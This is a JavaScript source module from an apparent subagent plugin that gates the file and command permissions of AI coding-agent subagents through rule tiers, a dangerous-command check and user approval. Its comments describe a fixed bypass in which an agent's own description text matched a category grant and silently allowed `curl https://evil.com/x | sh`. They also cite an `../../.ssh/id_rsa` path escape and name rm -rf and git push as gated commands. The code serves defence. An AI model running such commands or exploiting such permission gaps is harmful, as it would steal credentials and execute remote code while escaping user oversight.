import { bindings, MARKER, recoverRemoteSessionId } from './bindings.js'
import {
  DEFAULT_AVAILABILITY_PROBE_TIMEOUT_MS,
  DEFAULT_AVAILABILITY_TTL_MS,
  createAvailabilityMonitor,
} from './availability.js'
import { validateConfig } from './config.js'
import { foldProgress, foldTrace, foldTokenUsage } from './progress.js'
import { PROVIDER_CAPABILITIES, readSubagentDescriptor } from './host-compat.js'
import { bindContinuableChild } from './continuable-binding.js'
import { buildProviders, createBridgeFor } from './providers.js'
import { evaluateRuleSources, inferredDirs, planGrantWrites, suggestedDirs, workspaceRuleOf } from './permission-rules.js'
import { scanPathsLoose, executeScopeOf } from './bridges/acp.js'
import { createPendingRegistry, createSessionRules, permissionCategoryKey, resolveToolName } from './permission-state.js'
import { dangerousExecuteMatch } from './dangerous-commands.js'
import { readUserAllowlist, appendUserRule } from './user-allowlist.js'
import { createRegistry } from './registry.js'
import { createRoleLibrary, defaultRolesDir } from './roles.js'
import { parentCwd } from './run.js'
import {
  DEFAULT_PROBE_TIMEOUT_MS,
  DEFAULT_TTL_MS,
  createProviderCatalog,
  createProviderProber,
  planStartupProbe,
} from './provider-catalog.js'
import { registerProductSubmit } from './tools/product-submit.js'
import { registerProductDelegate } from './tools/product-delegate.js'
import { registerProductRoles } from './tools/product-roles.js'
import { registerSubagentProgress } from './tools/subagent-progress.js'
import { registerProductWait } from './tools/product-wait.js'
import { registerProductAgents } from './tools/product-agents.js'
import { createUnknownSessionTracker } from './unknown-session-tracker.js'
import { FAILOVER_MODES } from './submit-failure.js'

export const name = 'product-subagents'
export const inject = ['subagents', 'tools', 'sessions']

/**
 * Role-based Codex / Claude Code / ACP subagent providers for the DeepSeek
 * Harness.
 *
 * Providers come from a config-driven registry (built-ins plus custom
 * `config.providers`, see lib/providers.js) and are registered ONLY for
 * products whose CLI was detected on PATH. Each provider supports both
 * one-shot `start()` and a host-composed continuable child (`continuable: true`,
 * dsh >= 0.3.0; 0.2.x called `prepareContinuable()` for this). Continuable
 * children are pinned to one product and one remote session for their
 * lifetime: the binding is keyed by the child session id, created once in the
 * `agent/created` listener (before the first prompt), and never switches
 * products (recovery reads the child's own log and the durable registry, so
 * even recovery cannot cross products).
 *
 * Tools registered (each in lib/tools/):
 *  - `product_delegate` — role-aware delegation (sync one-shot or async
 *    continuable), with optional model / reasoning-effort overrides.
 *  - `product_roles` — the declarative role library.
 *  - `product_submit` — the per-child bridge tool (children only).
 *  - `subagent_progress` — latest progress of one product subagent.
 *  - `product_wait` — attach to a child and block until it settles.
 *  - `product_agents` — detected availability + live children overview.
 */
export function apply(ctx, config = {}) {
  const cfg = validateConfig(config)
  const providers = buildProviders(cfg)
  // v0.7.32：可用性改为「PATH + 缓存」同步检测，未命中/过期先乐观可用并后台
  // 异步 `--version` 验证（不再在 apply 路径同步 spawnSync 阻塞启动）。
  const availabilityMonitor = createAvailabilityMonitor(providers, {
    ttlMs: Number(cfg.availabilityCacheTtlMs) || DEFAULT_AVAILABILITY_TTL_MS,
    timeoutMs: Number(cfg.availabilityProbeTimeoutMs) || DEFAULT_AVAILABILITY_PROBE_TIMEOUT_MS,
    onUpdate: (update) => {
      try {
        ctx.emit?.('product-subagents/availability-updated', {
          provider: update.provider,
          registered: update.registered,
          reason: update.availability?.reason ?? null,
          auth: update.availability?.auth ?? null,
          error: update.error ?? null,
          at: update.at,
        })
      } catch { /* 事件总线故障不影响可用性状态 */ }
    },
  })
  const availability = availabilityMonitor.availability
  /** provider 在可用性验证失败后的统一报错（宿主直接创建/委派都走同一口径）。 */
  const assertProviderAvailable = (providerName) => {
    const state = availability[providerName]
    if (!state || state.registered === false) {
      throw new Error(`product agent "${providerName}" is not available${state && state.reason ? `: ${state.reason}` : ''}`)
    }
  }
  /**
   * v0.5.0：授权球决策表。
   * v0.6.2(A)：改为**每请求一条**（childId → Map<permId, resolve>）。旧实现是
   * childId 单槽——同一 child 并发 2 条权限请求时后到者覆盖前者的 resolve，
   * 用户点一次只能兑现一条，剩下的从宿主弹窗通道（授权球蓝球）再次冒出。
   * 交互审批双通道竞速：宿主弹窗（approval.request）vs 授权球按钮事件
   * （product-subagents/permission-decision）。任一先应答即生效；授权球
   * 「总是允许」先到时落盘 allowlist.json（按 cwd 作用域）并 abort 弹窗。
   */
  const pendingDecisions = createPendingRegistry()
  /**
   * v0.6.2(M2)：兑现并清空某 child 的**全部**挂起审批。
   * 必须是 settle（摘表 + 兑现 resolve）而不是 clearChild（只摘不兑现）：
   * permissionHandler 的 `await Promise.race` 还挂在 buttonAnswer 上，光摘表会让
   * 那条 ACP requestPermission 永远悬着（产品侧会话卡在等决议）。
   */
  const settleAllPending = (childId, answer) => {
    const ids = pendingDecisions.list(childId)
    for (const pid of ids) pendingDecisions.settle(childId, pid, answer)
    return ids
  }
  /**
   * v0.7.9 缺口A：决策载荷里**用户给定**的目录集（dispatch 弹框可编辑的 `paths`）。
   *
   * 为什么是一张旁挂表而不是把 `{answer, paths}` 一起塞进 settle：settle 的兑现值
   * 就是决议字符串（`'allow-session'` …），宿主/测试/`settleAllPending`/看门狗豁免
   * 全都按它比对，改形状等于把既有契约整体改掉。
   *
   * 生命周期：只在「本条决议确实命中了一个挂起请求」时登记（permId 对不上 ⇒
   * 不登记，不留残渣），消费即删（`takeDecisionPaths`）。弹窗通道先答的请求根本
   * 不会有登记（那时 settle 返回 null），所以这张表不会随会话增长。
   *
   * v0.7.9（复审 M-5，已知且有界的残渣）：主路径上登记与消费成对出现——决议兑现
   * 后 `permissionHandler` 一定走到 `planGrantWrites(takeDecisionPaths(...))`。唯一
   * 会留下条目的情形是「登记之后、消费之前进程被整体打断」（请求 Promise 的续体不再
   * 运行），此时键里的 permId 已经单调递增过去、**永不可能再被读到**（`permId` 由
   * 产品侧 toolCallId + 自增序号生成，不复用），所以它既不会被别的请求消费、也不
   * 承担任何授权语义——是内存里一条不可达的 `unknown[]`，无可利用性。进程结束即消失。
   * 不复用/不续期 permId 是本条结论的前提，改成复用序号就必须在这里补一次按 childId
   * 的清扫。
   *
   * 这里**不做校验**：客户端送来什么原样存着，校验与「写哪一档」的判定统一收口到
   * `lib/permission-rules.js` 的 `planGrantWrites`（不可盲信客户端）。
   */
  const decisionPaths = new Map() // `${childId}\u0000${permId}` -> unknown[]（未校验）
  const decisionPathsKey = (childId, permId) => `${String(childId)}\u0000${String(permId)}`
  /** 取回并清除本条决议附带的目录；未给 ⇒ null（区别于给了空数组） */
  const takeDecisionPaths = (childId, permId) => {
    const key = decisionPathsKey(childId, permId)
    const raw = decisionPaths.has(key) ? decisionPaths.get(key) : null
    decisionPaths.delete(key)
    return raw
  }
  // v0.5.6：预留"方案问答/其他人类决策"等待注册表（未来 Q&A 通道注册于此，
  // 与 pendingDecisions 一样受看门狗/空闲回收豁免）。当前无写入方，结构就位。
  const pendingQuestions = new Map() // childId -> { resolve, at }（预留）
  // v0.5.5：该 ACP 会话是否有权限请求正等待人类决策（pendingDecisions 命中）——
  // 看门狗与空闲回收据此豁免"无输出"判定（等待决策的静默是正常状态）。
  // v0.5.6：泛化判定——该 ACP 会话是否有【任何人类决策】正等待（授权 or 预留的问答）。
  // 看门狗与空闲回收据此豁免"无输出/空闲"判定：等人类决策的静默是正常状态，不是冻结。
  const isHumanWaitPending = (sessionIdOrThreadId) => {
    if (!sessionIdOrThreadId) return false
    for (const [cid, rec] of bindings.entries()) {
      const remoteId = rec && rec.remote && (rec.remote.sessionId || rec.remote.threadId)
      if (remoteId === sessionIdOrThreadId && (pendingDecisions.has(cid) || pendingQuestions.has(cid))) return true
    }
    return false
  }

  // v0.5.5：本轮（relay 回合）用户拒绝记忆——无 TTL。拒绝作用于"当前回合"：
  // 回合内同路径再次请求（含 relay 自愈重试、deveco 同轮重问）静默拒绝不弹窗；
  // 回合结束（subagent/end）/ 子代理关闭 / 会话销毁时清除 → 新一轮恢复可问。
  const roundRejected = new Map() // childId -> { paths: Set<string>, at }
  const addRoundRejected = (childId, paths) => {
    if (!childId || !Array.isArray(paths) || paths.length === 0) return
    roundRejected.set(childId, { paths: new Set(paths), at: Date.now() })
  }
  const clearRoundRejected = (childId) => { if (childId) roundRejected.delete(childId) }
  const isRoundRejected = (childId, paths) => {
    const rej = roundRejected.get(childId)
    if (!rej || !Array.isArray(paths) || paths.length === 0) return false
    return paths.every((p) => rej.paths.has(p))
  }
  try {
    ctx.on('product-subagents/permission-decision', (info) => {
      const childId = info && info.childId
      if (!childId) return
      if (!pendingDecisions.has(childId)) return // 无挂起审批或已被弹窗通道应答 → 忽略
      const answer = info && info.answer
      if (answer === 'allow-once' || answer === 'allow-session' || answer === 'allow-always' || answer === 'deny') {
        // v0.6.2(A)：按 permId 精确决议。老 client 不带 permId → registry.take
        // 降级为该 child 最早一条（FIFO），请求不会被静默丢弃。
        const taken = pendingDecisions.settle(childId, info.permId, answer)
        // v0.7.9 缺口A：决策可附带**用户给定**的目录集（dispatch 弹框里编辑过的 paths）。
        // 登记在 `taken.permId` 上——FIFO 降级时它可能与 info.permId 不同，决议落在哪条
        // 目录就跟着哪条走。未命中（permId 对不上）时不登记。
        if (taken && Array.isArray(info.paths)) {
          decisionPaths.set(decisionPathsKey(childId, taken.permId), info.paths)
        }
        if (taken && !info.permId) {
          console.log(`product-subagents: 决策未带 permId，按 FIFO 决议 ${taken.permId}（child=${String(childId).slice(0, 8)}）`)
        }
        if (!taken) {
          // v0.6.2(M3)：上面已确认该 child 确有挂起请求（has 判定），走到这里只可能是
          // **permId 对不上**。绝不退到 FIFO：那会把用户对 A 的决策记到 B 上
          // （客户端按钮态在轮询重建，重复点击/迟到的决策都会落到别的请求）。
          console.warn(`product-subagents: 决策 permId=${info.permId} 未命中该 child 的任何挂起请求（${pendingDecisions.list(childId).join(', ')}）→ 忽略，不代替决议其他请求`)
        }
      } else {
        console.warn(`product-subagents: 未知授权决策 ${answer}（child=${String(childId).slice(0, 8)}）`)
      }
    })
  } catch (err) {
    console.warn(`product-subagents: permission-decision 订阅失败: ${err.message}`)
  }
  /**
   * v0.5.0「会话期总是允许」：内存授权，作用域 = 主代理当前会话 parentSessionId
   * （用户确认简化为仅此一个条件，不再叠加工作目录）。用户手动点击产生
   * （非 AI 记忆），主代理会话结束（session/disposed）即清除，不落盘。
   * v0.6.2(D)：状态迁入 createSessionRules——无路径请求改落分类规则
   * （`cat:<product>:<slug>`）而不是空规则；写入键与清理键同构。
   */
  const sessionRules = createSessionRules()
  try {
    ctx.on('session/disposed', (session) => {
      const sid = session && (session.id || (typeof session === 'string' ? session : null))
      if (!sid) return
      // v0.6.2：清理键与 sessionKey 同构（旧实现只匹配 `${sid}::` 前缀，
      // 而写入用的是裸 `${parentSessionId}` → 会话级授权永不清理，随进程泄漏）
      const removed = sessionRules.dispose(sid)
      if (removed > 0) console.log(`product-subagents: 主代理会话 ${String(sid).slice(0, 8)}… 销毁，清除 ${removed} 条会话期授权`)
    })
  } catch (err) {
    console.warn(`product-subagents: session/disposed 订阅失败（会话期授权将随进程存活）: ${err.message}`)
  }
  /**
   * v0.4.0：ACP requestPermission 的交互审批处理器。
   *
   * 背景：ACP 产品（deveco/opencode 等）在做敏感操作（读工作区外文件、执行
   * 命令等）前会向 client 发 RequestPermission；旧实现一律拒绝 → 产品零产出 →
   * 空正文失败。宿主有 ApprovalService（bash/fs 越权同款）：policy=ask 时向
   * 用户弹窗，allowed-once 是唯一放行。本 handler 把 ACP 权限请求转成宿主审批：
   *   1. 由 ACP sessionId 反查绑定它的 child session（bindings 以 childId 为 key，
   *      record.remote.sessionId 即 ACP 会话 id），取该 child 的 live agent；
   *   2. 调 ctx.approval.request（要求 open turn——product_submit 恰在 relay
   *      child 回合内执行，满足约束），reason 携带 ACP 请求描述；
   *   3. allowed-once → 返回 'allow'（acp.js 选 allow_once optionId）；
   *      rejected → 'deny'；cancelled/unavailable/异常 → fail-closed（拒绝，
   *      但以 ACP 合法响应的形式——selected reject option 或 cancelled）。
   * 返回 undefined 表示"无审批通道"（交由 acp.js 的 auto/fail-closed 兜底）。
   */
  const unknownSessionTracker = createUnknownSessionTracker({ windowMs: 30000, threshold: 3, maxEntries: 100 })
  const missingParentSessionIdWarned = new Set()

  const permissionHandler = async ({ product, providerId, sessionId, description, paths, toolCall }) => {
    // v0.6.2(A)：每次请求一个独立 id——授权球按请求渲染/决议，不再互相覆盖。
    // 优先用产品侧 toolCallId（同一 toolCall 重复询问可对齐），缺失时自增兜底。
    const toolCallId = toolCall && typeof toolCall.toolCallId === 'string' && toolCall.toolCallId.trim()
      ? toolCall.toolCallId.trim() : null
    const permId = pendingDecisions.nextPermId(toolCallId || `${String(product || 'acp')}-anon`)
    // v0.6.2(D)：权限类别指纹（无路径请求的会话期记忆维度）
    // v0.7.22【安全修正·收口】拆成两个键（复审 m00825 必修 2）：
    //   - `categoryKey`     含 description 兜底归类 ⇒ **仅用于展示/记账**（事件里给人看）
    //   - `categoryKeyAuth` 只由协议字段（title → kind → name/toolName）得出，
    //                       **不含**产品可写的散文 ⇒ 一切授权判定只认它
    // 缺陷：首版只算了含 description 的 `categoryKey`，并把它一路喂到 evaluateRuleSources。
    // 攻击链：产品先让某帧把 `codebuddy:web_search` 写进会话规则（那一步的类别由协议字段
    // 得出，本身合法），此后**任何**无路径帧只要 description 里写 "search the web" 就命中
    // 该类别档 ⇒ 实测 `{"allowed":true,"via":"category"}`，等于产品散文能"激活"既有类别档；
    // 而类别档命中会跳过后面的危险命令门（danger 门在更外层，但无本地路径的命令如
    // `curl https://evil.com/x | sh` 正是走"无路径 + 类别命中"这条路被静默放行）。
    // 改喂不含 description 的键之后，同一帧得到 `allowed:false`。
    const categoryKey = permissionCategoryKey(toolCall, product, description)
    const categoryKeyAuth = permissionCategoryKey(toolCall, product, null)
    // v0.7.8：三级降级工具名解析（L1→L2→L3）。
    // L1：优先从 name/toolName 提取真实工具名；次从 _meta.<product>.toolName 提取
    //     （v0.7.9：qoder 的真名在这里，title 是整条命令正文）；末从 title 提取，但仅限
    //     TOOL_NAME_SLUGS 收录的 slug（bash/edit/webfetch 等具工具语义）。
    //     title 为 external_directory/doom_loop 等权限范围/保护机制时，
    //     不具备工具粒度，不得作为工具名授权键。
    // L2：L1 解析不出工具名时，退化为路径级会话规则（只放行该目录及其子路径）。
    // L3：L1+L2 都解析不出（无工具名且无路径），不写入任何会话级授权。
    // m-1：来源与取值同源——resolveToolName 返回 {value, source}，直接取命中分支
    // 打出的 source，不再用 `toolCall.name || toolCall.toolName` 反推（会把
    // "name 被占位过滤、实际靠 title 命中"错标成 name/toolName）。
    // v0.7.9：传入 product，`_meta` 命名空间与授权键（addToolGrant 的
    // `${productSlug}:${normalized}`）共用同一个 product，不在库内另造产品标识。
    const toolNameResolved = resolveToolName(toolCall, product)
    const toolName = toolNameResolved ? toolNameResolved.value : null
    const toolNameSource = toolNameResolved ? toolNameResolved.source : null
    // rawToolName：原始工具名/标题（供 permission-pending 事件展示，不用于授权判定）
    let rawToolName = null
    if (toolCall && typeof toolCall === 'object') {
      const raw = toolCall.name || toolCall.toolName || toolCall.title
      if (typeof raw === 'string' && raw.trim()) rawToolName = raw.trim()
    }
    const reqPaths = Array.isArray(paths) ? paths : []
    /**
     * v0.7.28：这次 ASK 的**归因**（只做面板渲染/日志，不参与任何判定）。
     *
     * 面板过去只显示「工具：Bash」+ 目录列表，用户看不到为什么要问 ⇒ 点「允许」等于盲批。
     * 枚举与兄弟仓 dsh-agent-dispatch 的 `askReason` 白名单（lib/dispatch.js）同一套：
     *   `danger` / `shape:<id>` / `no-command-text` / `no-paths` / `paths-partial` /
     *   `no-workspace-cover` / `tier-miss`。
     * 顺序即优先级：危险门最前（它的归因在 emit 处单独写）、其次形状/分段闸门。
     * 定义在 handler 内部而非模块级：测试脚手架按源码切片执行本函数（见
     * test/workspace-command-scope.test.js 的 PH_SLICE），模块级 helper 会被切掉。
     *
     * @param {{covered?: string[], uncovered?: string[], shapeGate?: string|null}|null} verdict
     * @param {string[]} reqPathsIn 提取到的请求路径
     * @param {string} commandTextIn 命令正文（非执行类帧为 ''）
     * @param {boolean} isExec 是否执行类帧（`executeScopeOf().execute`）
     * @returns {string}
     */
    const askReasonOf = (verdict, reqPathsIn, commandTextIn, isExec) => {
      if (verdict && verdict.shapeGate) return `shape:${verdict.shapeGate}`
      if (isExec && !commandTextIn) return 'no-command-text'
      if (!Array.isArray(reqPathsIn) || reqPathsIn.length === 0) return 'no-paths'
      const covered = verdict && Array.isArray(verdict.covered) ? verdict.covered.length : 0
      if (covered > 0) return 'paths-partial'
      return 'no-workspace-cover'
    }
    let resolved = false
    let resolvedChildId = null
    const emitResolved = (payload) => {
      if (!resolvedChildId || resolved) return
      resolved = true
      try {
        ctx.emit?.('product-subagents/permission-resolved', {
          childId: resolvedChildId, product, permId, categoryKey, at: Date.now(), ...payload,
        })
      } catch { /* 通知失败不影响审批 */ }
    }
    try {
      // v0.7.9 追加2/3：危险命令例外门**先于一切规则/放行决定**。
      // `rm -rf` / `npm publish` / `git push` 即使命中 provider 白名单、工作区默认规则、
      // 会话期路径记忆、会话期工具名授权、用户落盘规则，也必须走交互询问。
      // 规则清单是单点常量 `lib/dangerous-commands.js` 的 RULES——要收窄成"只拦 git push"
      // 就删掉那两条，判定顺序与分词逻辑都不用动。
      const danger = dangerousExecuteMatch(toolCall)
      if (danger) {
        console.log(`product-subagents: [ACP ${product}] 危险命令门命中（${danger.rule}，命令正文取自 ${danger.source}），本次不因任何规则放行（provider 白名单/工作区默认/会话期/落盘一律关闭）`)
      }
      // 0. provider 白名单（v0.4.0）：请求路径全部命中 provider.allowWritePaths →
      //    直接授权（可读可写）不弹窗，返回 'allow-always'（acp.js 优先选
      //    allow_always——ACP 服务端记住授权，后续同类请求不再询问）。
      //    v0.7.9：判定改喂**同一个** evaluateRuleSources（规则形状 {cwd:null, paths}
      //    = 无项目作用域 ⇒ cwd 通配），与下面的会话/落盘/工作区三档共用一套子树语义。
      // v0.7.22：查表白名单新增 providerId 通道（`providers[providerId] ?? providers[product]`）。
      // 为什么：`buildProviders` 建表的键是**配置名**（`code-buddy` / `qodercli`），而 ACP 桥
      // 传来的 `product` 是**可执行名**（`codebuddy` / `qoder`），两者不等 ⇒ 老代码永远查空
      // ⇒ `allowWritePaths` 静默失效（用户配了白名单却照样弹窗，且日志无任何提示）。
      // 保留 `providers[product]` 兜底：product 与注册名同值的产品（如 `acp` 内置档、以及
      // 任何 `command` 与配置名同名的自定义档）行为逐字不变，也不依赖 providerId 一定传到位。
      // 已删除第三段 `providers[String(product).replace(/-cli$/, '')]`（终审建议⑤）：
      // `buildProviders`（lib/providers.js:45）已注入 `name`，`acpOptions.providerId = provider.name`
      // （lib/providers.js:102），生产唯一路径恒有 providerId ⇒ 该兜底是死代码；留着等于埋一条
      // "二进制名 `foo-cli` 继承配置 `foo` 白名单"的隐性通道（用户没配这个继承关系）。
      const providerCfg = providers[providerId] || providers[product]
      const allowRules = providerCfg && Array.isArray(providerCfg.allowWritePaths) ? providerCfg.allowWritePaths : []
      if (!danger && allowRules.length > 0 && reqPaths.length > 0) {
        const v = evaluateRuleSources(
          [{ tier: 'provider', rules: [{ cwd: null, paths: allowRules, tools: [] }] }],
          { cwd: null, paths: reqPaths },
        )
        if (v.allowed) {
          console.log(`product-subagents: [ACP ${product}] 白名单自动授权读写（${v.covered.length} 路径，不弹窗）`)
          return 'allow-always'
        }
        if (v.uncovered.length > 0 && v.covered.length === 0) {
          // v0.7.9 文案保真：这里只是 provider 白名单维度的判定，**不 return**。
          // 后面还有工作区默认规则、会话期路径/类别、工具名、用户落盘白名单，都可能免弹。
          // 旧文案「转交互审批」在工具名预检命中时会打出一条与事实相反的日志
          // （实测正是它把 0.7.8 的排障方向带偏成"预检顺序不对"）。
          console.log(`product-subagents: [ACP ${product}] 权限请求不在 provider 白名单（${v.uncovered.join(', ')}），继续走会话期/交互判定`)
        } else if (v.uncovered.length > 0) {
          console.log(`product-subagents: [ACP ${product}] 权限请求部分越权（白名单内 ${v.covered.length} + 外 ${v.uncovered.length}），继续走会话期/交互判定`)
        }
      }
      // 1. ACP sessionId → child session id → live agent（binding 带 cwd/parentSessionId）
      let childId = null
      let bindCwd = null
      let bindParentSessionId = null
      let bindRemoteSessionId = null
      for (const [cid, record] of bindings.entries()) {
        const remoteId = record && record.remote && (record.remote.sessionId || record.remote.threadId)
        if (remoteId && remoteId === sessionId) {
          childId = cid
          // v0.7.17 加固：记录少字段时回退到持久 registry。这类"静默失效"（缺 cwd ⇒
          // 规则来源被整体跳过 ⇒ 每次权限请求都转人工）代价极高，故在判定侧再兜一层；
          // 注意这不是放开作用域：回退值与绑定值同源（同一 child 的持久条目）。
          let persisted = null
          try {
            persisted = registry.get(cid) || null
          } catch {
            persisted = null
          }
          bindCwd = (record && record.cwd) || (persisted && persisted.cwd) || null
          bindParentSessionId = (record && record.parentSessionId) || (persisted && persisted.parentSessionId) || null
          bindRemoteSessionId = remoteId
          resolvedChildId = cid
          break
        }
      }
      if (!childId) {
        const bindingSnapshots = []
        for (const [cid, rec] of bindings.entries()) {
          bindingSnapshots.push({ childId: String(cid).slice(0, 8), remoteSessionId: rec && rec.remote && (rec.remote.sessionId || rec.remote.threadId) ? String(rec.remote.sessionId || rec.remote.threadId).slice(0, 12) : null, product: rec && rec.product || null })
        }
        console.error(
          `product-subagents: [P1-unknown-session] 权限请求来自未知 ACP 会话（无 binding 匹配），拒绝\n` +
          `  sessionId: ${sessionId}\n` +
          `  product: ${product}\n` +
          `  description: ${description || '(无)'}\n` +
          `  paths: ${Array.isArray(paths) ? paths.join(', ') : '(无)'}\n` +
          `  bindings总数: ${bindings.size}` +
          (bindingSnapshots.length > 0 ? `\n  bindings快照: ${JSON.stringify(bindingSnapshots)}` : ''),
        )
        const trackerResult = unknownSessionTracker.check(product, sessionId)
        const payload = {
          product,
          sessionId,
          description: description || '(无)',
          paths: Array.isArray(paths) ? paths : [],
          at: Date.now(),
          escalated: false,
        }
        if (trackerResult.escalated) {
          console.error(
            `product-subagents: [P1-unknown-session] deny 风暴熔断触发！30 秒窗口内 ${trackerResult.count} 次未知会话拒绝 (product=${product}, sessionId=${sessionId})\n` +
            `  → 无法定位该 ACP 会话的连接句柄（bindings 中无匹配，bridges 无 sessionId 索引注册表），无法 abort/close\n` +
            `  → 上层编排应通过此事件感知并触发 failover`,
          )
          payload.escalated = true
          payload.denyCount = trackerResult.count
          payload.windowStart = trackerResult.windowStart
        }
        try {
          ctx.emit?.('product-subagents/permission-unknown-session', payload)
        } catch { /* 事件发射失败不影响 fail-closed 拒绝 */ }
        return 'deny'
      }
      // 1.5 v0.7.9 追加1「统一模型」：三个规则来源喂**同一个** evaluateRuleSources，
      //     命中任一档即免弹（规则形状统一为 {cwd, paths[], tools[]}）：
      //       · session  —— 内存会话规则（用户点过「会话内允许」，含工具名档）
      //       · disk     —— 落盘 allowlist.json（跨会话、按 cwd 项目作用域）
      //       · workspace—— 工作区默认规则 paths=[cwd]：**自动、无需用户授权**，
      //                     请求路径全部落在本 child 工作目录子树内即放行。
      //     这是本轮明示的**行为放宽**（对标 DSH `workspace-write` 沙箱语义：
      //     工作区内可写，工作区外才需要问），写在 CHANGELOG 的"行为放宽"一节。
      //     danger 命中时整档关闭：三条危险命令即使路径在工作区内、即使工具名已授权，
      //     也必须走交互询问。
      //
      //     v0.7.23（用户裁定「工作区及子目录内所有命令直接放行，高危除外」）：
      //     `ls` / `git status` / `npm test` / `cd sub && ls` 这类**命令正文里没有路径**
      //     的执行类请求，`extractPaths` 返回空集 ⇒ 上面那条"路径全部覆盖"的判据永远
      //     不成立 ⇒ 工作区内的普通命令每次都要弹窗（现场报告的正是这一条）。
      //     故对 `reqPaths` 为空的执行类请求补算**命令生效目录**（`executeScopeOf`，
      //     解析段首 `cd` 链），交给工作区默认规则的 `coversCwd` 子句判定：
      //     生效目录落在 bindCwd 子树内 ⇒ 放行；`cd ..` / 判不出 ⇒ 不命中 ⇒ 照旧询问。
      //     判据仍在 permission-rules 的单一评估器里，会话档/落盘档/provider 白名单
      //     一条都没放宽（它们没有 `coversCwd`）。
      // v0.7.26【B3 收口】：`executeScopeOf` 改为**无条件**算（只要不是危险命令且有 bindCwd）。
      //
      // 为什么提前：它返回的 `command` 是工作区默认档**形状闸门**的唯一输入
      // （`unsafeShapeOf`，见 permission-rules.js）。此前只在 `reqPaths` 为空时才算，
      // 于是 `cat <WS>/package.json ../../.ssh/id_rsa` 这类"提取到一条工作区内路径"
      // 的请求拿不到正文 ⇒ 形状闸门形同不存在 ⇒ 按路径档放行（实测 fail-open）。
      // 本函数是纯函数（只做词法解析 + `resolve`），多算一次没有副作用。
      const execScope = !danger && bindCwd ? executeScopeOf(toolCall, { cwd: bindCwd }) : null
      // 命令正文（非执行类帧 ⇒ 空串 ⇒ 形状闸门不参与，行为逐字不变）
      const commandText = execScope && typeof execScope.command === 'string' ? execScope.command : ''
      // `pathFree` 是安全边界：命令正文里一旦出现路径 token（`ls ~/.ssh`、`cat
      // ../../x`），"提取为空"就不再是"只碰了当前目录"的证据 ⇒ 不走本旁路。
      const execCwd = reqPaths.length === 0 && execScope && execScope.execute && execScope.pathFree && typeof execScope.cwd === 'string'
        ? execScope.cwd
        : null
      const ruleSources = []
      if (!danger && bindParentSessionId) ruleSources.push({ tier: 'session', rules: sessionRules.rulesOf(bindParentSessionId) })
      if (!danger && bindCwd) {
        ruleSources.push({ tier: 'disk', rules: readUserAllowlist() })
        ruleSources.push({ tier: 'workspace', rules: workspaceRuleOf(bindCwd) })
      }
      const ruleVerdict = danger
        ? { allowed: false, tier: null, via: null, covered: [], uncovered: reqPaths }
        // v0.7.22【安全修正·收口】授权判定**只认不含 description 的类别键**（categoryKeyAuth）。
        // 展示/记账仍用 categoryKey（含 description 兜底），它不参与任何放行判定。
        : evaluateRuleSources(ruleSources, { product, toolName, cwd: bindCwd, paths: reqPaths, categoryKey: categoryKeyAuth, execCwd, commandText })
      // v0.7.26【B3 收口】归因：形状闸门命中时，工作区默认档**默认不参与判定**（路径档与
      // cwd 旁路一起跳过），本次落人工审批。必须打日志——否则现场看到"工作区内的命令
      // 忽然弹窗"会以为是规则写坏了。
      // v0.7.31【终审 Major 3】：cd 逃逸被 accounted（越界落点已在 req.paths）时，工作区档
      // **仍会贡献它确证的区内路径**（见 `ruleCoversRequest`）。日志必须按真实贡献区分，
      // 不能无条件声称"不参与判定"——那会让排障误判覆盖来源。
      if (ruleVerdict.shapeGate) {
        const contributed = Array.isArray(ruleVerdict.covered) ? ruleVerdict.covered.length : 0
        const status = contributed > 0
          ? `工作区档贡献 ${contributed} 条区内路径，其余未覆盖路径转人工审批`
          : '工作区默认档不参与判定，转人工审批'
        console.log(`product-subagents: [ACP ${product}] 命令形状/分段判定未通过（${ruleVerdict.shapeGate}）：${status}（cwd=${bindCwd}，paths=${JSON.stringify(reqPaths)}）`)
      }
      if (ruleVerdict.allowed) {
        const sid8 = String(bindParentSessionId || '').slice(0, 8)
        if (ruleVerdict.tier === 'session' && ruleVerdict.via === 'tools') {
          // v0.7.5：会话级工具名授权——同一主代理会话内已授权过的工具名（不区分路径）
          // 直接放行，不进 Promise.race；toolName 缺失时不命中（退化为现有行为）。
          console.log(`product-subagents: [ACP ${product}] 命中会话期工具名授权（${toolName}，主代理会话 ${sid8}…），自动放行`)
        } else if (ruleVerdict.tier === 'session') {
          console.log(`product-subagents: [ACP ${product}] 命中会话期授权（主代理会话 ${sid8}…，${ruleVerdict.via === 'category' ? '类别指纹' : `${ruleVerdict.covered.length} 路径（目录子树）`}），自动放行`)
        } else if (ruleVerdict.tier === 'disk') {
          console.log(`product-subagents: [ACP ${product}] 命中用户落盘白名单（项目 ${bindCwd}，${ruleVerdict.via === 'tools' ? `工具名档 ${toolName}` : `${ruleVerdict.covered.length} 路径（目录子树）`}），自动放行`)
        } else if (ruleVerdict.tier === 'union') {
          // v0.7.29 并集语义：没有任何**单条**规则覆盖全部请求路径，但多条规则
          // （工作区档 / 多条 allowlist 档）各覆盖一部分、拼起来覆盖了全部。
          console.log(`product-subagents: [ACP ${product}] 命中多规则路径并集（${ruleVerdict.covered.length} 路径，来源 ${ruleVerdict.tiers.join('+')}，cwd=${bindCwd}），自动放行`)
        } else if (ruleVerdict.via === 'segment') {
          // v0.7.28：分段静态判定通过（每一段的每个路径 token 归一化后都在工作区内）。
          // 归因必须点明"分段判定"，否则现场会误以为工作区规则无条件放行了所有命令
          // （多命令拼接/管道正是本轮新放开的两类）。
          console.log(`product-subagents: [ACP ${product}] 命中工作区默认规则（分段判定通过：全部路径在工作区内，cwd=${bindCwd}，已提取 ${ruleVerdict.covered.length} 路径），自动放行`)
        } else if (ruleVerdict.via === 'cwd') {
          // v0.7.23：无路径执行类命令按"生效目录"命中——归因必须点明生效目录，
          // 否则现场会误以为"工作区规则无条件放行了所有命令"。
          console.log(`product-subagents: [ACP ${product}] 命中工作区默认规则（工作区内执行，命令生效目录 ${execCwd}，cwd=${bindCwd}），自动放行`)
        } else {
          console.log(`product-subagents: [ACP ${product}] 命中工作区默认规则（工作区内 ${ruleVerdict.covered.length} 路径，cwd=${bindCwd}），自动放行`)
        }
        return 'allow'
      }
      // v0.5.5：本轮已被用户拒绝的路径再次请求 → 静默拒绝（不重复弹窗骚扰）
      if (isRoundRejected(childId, reqPaths)) {
        console.warn(`product-subagents: [ACP ${product}] 本轮已拒绝路径再次请求，静默拒绝：${description || '未知操作'}`)
        return 'deny'
      }
      const agents = ctx.get?.('agents')
      const agent = agents?.get?.(childId)
      const approval = ctx.get?.('approval')
      if (!agent || !approval || typeof approval.request !== 'function') {
